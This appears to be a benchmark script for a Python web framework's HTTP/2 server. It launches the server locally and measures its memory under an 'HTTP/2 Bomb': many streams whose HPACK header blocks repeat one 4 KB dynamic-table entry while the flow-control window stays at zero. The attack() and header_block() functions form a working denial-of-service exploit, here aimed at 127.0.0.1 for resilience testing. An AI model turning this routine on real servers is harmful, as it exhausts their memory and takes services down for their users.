"""Server memory held by HPACK-amplified HTTP/2 requests behind a zero window.

The "HTTP/2 Bomb" class (Apache httpd CVE-2026-49975, nginx 1.29.8): a client
puts one ~4 KB header into the HPACK dynamic table, then opens many streams
whose header blocks repeat that entry by its one-byte index. Each stream
costs the client ~20 bytes on the wire and the server up to the header-list
limit once decoded. With SETTINGS_INITIAL_WINDOW_SIZE=0 the server can send
no response DATA, so the streams, and what the server keeps for them, stay
until the server gives up on them.

This starts `serve()` in a subprocess (cleartext HTTP/2, prior knowledge),
opens `--connections` connections of `--streams` such streams each to a path
the app does not have (a 404 needs no handler cooperation), and samples the
server's RSS: before, at the peak, and after `--write-timeout` has reset the
stalled streams. It reports the decoded header bytes the client asked the
server to hold and the RSS growth per connection.

    uv run --with psutil python benchmarks/server/h2_header_bomb.py
    uv run --with psutil python benchmarks/server/h2_header_bomb.py \\
        --python /tmp/rel/bin/python --connections 50
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve()
sys.path.insert(0, str(HERE.parents[2]))

from tests.cython.h2wire import (  # noqa: E402
    FLAG_END_HEADERS,
    FLAG_END_STREAM,
    H2_PREFACE,
    TYPE_HEADERS,
    TYPE_SETTINGS,
    hpack_int,
    hpack_string,
    indexed,
    pack_frame,
)

SETTINGS_INITIAL_WINDOW_SIZE = 0x4
IDX_METHOD_GET = 2
IDX_SCHEME_HTTP = 6
IDX_PATH = 4
IDX_AUTHORITY = 1
FIRST_DYNAMIC = 62
ENTRY_OVERHEAD = 32  # RFC 7541 4.1


def server_main(port: int, write_timeout: float) -> None:
    from stario import App, Route, Writer
    from stario.http.config import RequestPolicy, ServerConfig
    from stario.http.server import serve
    from stario.telemetry import Span

    async def stats(c, w: Writer) -> None:
        w.json({"pid": os.getpid()})

    async def bootstrap(app: App, span: Span):
        app.add(Route("GET /stats"), stats)
        yield

    policy = RequestPolicy(write_timeout=write_timeout)
    config = ServerConfig(
        host="127.0.0.1", port=port, requests=policy, graceful_shutdown_timeout=0.5
    )
    print(json.dumps({"python": sys.version.split()[0]}), flush=True)
    asyncio.run(serve(bootstrap, config=config))


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def header_block(first: bool, repeats: int, value_len: int) -> bytes:
    parts = [
        indexed(IDX_METHOD_GET),
        indexed(IDX_SCHEME_HTTP),
        hpack_int(IDX_PATH, 4, 0x00) + hpack_string(b"/bomb-target-absent"),
        hpack_int(IDX_AUTHORITY, 4, 0x00) + hpack_string(b"127.0.0.1"),
    ]
    if first:
        # Literal with incremental indexing, new name: becomes index 62.
        parts.append(b"\x40" + hpack_string(b"x-b") + hpack_string(b"a" * value_len))
        repeats -= 1
    parts.extend(indexed(FIRST_DYNAMIC) for _ in range(repeats))
    return b"".join(parts)


async def attack(
    port: int, streams: int, repeats: int, value_len: int
) -> tuple[asyncio.StreamWriter, int, int]:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    settings = SETTINGS_INITIAL_WINDOW_SIZE.to_bytes(2, "big") + (0).to_bytes(4, "big")
    out = [H2_PREFACE, pack_frame(TYPE_SETTINGS, 0, 0, settings)]
    wire = 0
    for i in range(streams):
        block = header_block(i == 0, repeats, value_len)
        wire += len(block) + 9
        out.append(
            pack_frame(
                TYPE_HEADERS, FLAG_END_HEADERS | FLAG_END_STREAM, 1 + 2 * i, block
            )
        )
    writer.write(b"".join(out))
    await writer.drain()

    async def sink() -> None:
        # Read (and drop) what the server sends; never ACK, never open windows.
        while await reader.read(65536):
            pass

    asyncio.get_running_loop().create_task(sink())
    return writer, wire, streams * repeats * (len(b"x-b") + value_len)


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--serve", nargs=2, metavar=("PORT", "WRITE_TIMEOUT"))
    ap.add_argument("--python", default=sys.executable)
    ap.add_argument("--connections", type=int, default=20)
    ap.add_argument("--streams", type=int, default=256)
    ap.add_argument("--header-bytes", type=int, default=64 * 1024)
    ap.add_argument("--write-timeout", type=float, default=5.0)
    args = ap.parse_args()
    if args.serve:
        server_main(int(args.serve[0]), float(args.serve[1]))
        return

    import psutil

    value_len = 4096 - ENTRY_OVERHEAD - len(b"x-b") - 16
    # Fill the header list up to its limit (name + value + 32 per field,
    # as nghttp2 counts it), leaving room for the pseudo-headers.
    repeats = max((args.header_bytes - 512) // (value_len + 3 + ENTRY_OVERHEAD), 1)

    port = free_port()
    env = {k: v for k, v in os.environ.items() if k not in ("PYTHONPATH", "PYTHONHOME")}
    proc = subprocess.Popen(
        [args.python, "-u", str(HERE), "--serve", str(port), str(args.write_timeout)],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        env=env,
    )
    try:
        info = json.loads(proc.stdout.readline())  # type: ignore[union-attr]
        deadline = time.monotonic() + 30
        while True:
            try:
                socket.create_connection(("127.0.0.1", port), timeout=1).close()
                break
            except OSError:
                if time.monotonic() > deadline or proc.poll() is not None:
                    raise RuntimeError("server did not start") from None
                time.sleep(0.1)
        ps = psutil.Process(proc.pid)
        time.sleep(0.5)
        base = ps.memory_info().rss

        async def run() -> dict[str, object]:
            writers = []
            wire = held = 0
            for _ in range(args.connections):
                w, n, h = await attack(port, args.streams, repeats, value_len)
                writers.append(w)
                wire += n
                held += h
            peak = base
            t0 = time.monotonic()
            while time.monotonic() - t0 < 2.0:
                peak = max(peak, ps.memory_info().rss)
                await asyncio.sleep(0.05)
            await asyncio.sleep(args.write_timeout + 3.0)
            after = ps.memory_info().rss
            for w in writers:
                w.close()
            return {"wire": wire, "held": held, "peak": peak, "after_timeout": after}

        r = asyncio.run(run())
    finally:
        proc.send_signal(signal.SIGTERM)
        try:
            proc.wait(5)
        except subprocess.TimeoutExpired:
            proc.kill()

    mib = 1024 * 1024
    growth = r["peak"] - base  # type: ignore[operator]
    print(
        f"python {info['python']}, {args.connections} connections x {args.streams} streams"
    )
    print(f"client wire bytes    {r['wire'] / 1024:10.1f} KiB")
    print(f"decoded header bytes {r['held'] / mib:10.1f} MiB")  # type: ignore[operator]
    print(f"server RSS base      {base / mib:10.1f} MiB")
    print(f"server RSS peak      {r['peak'] / mib:10.1f} MiB")  # type: ignore[operator]
    print(f"growth / connection  {growth / args.connections / mib:10.2f} MiB")
    print(f"RSS after timeout    {r['after_timeout'] / mib:10.1f} MiB")  # type: ignore[operator]


if __name__ == "__main__":
    main()
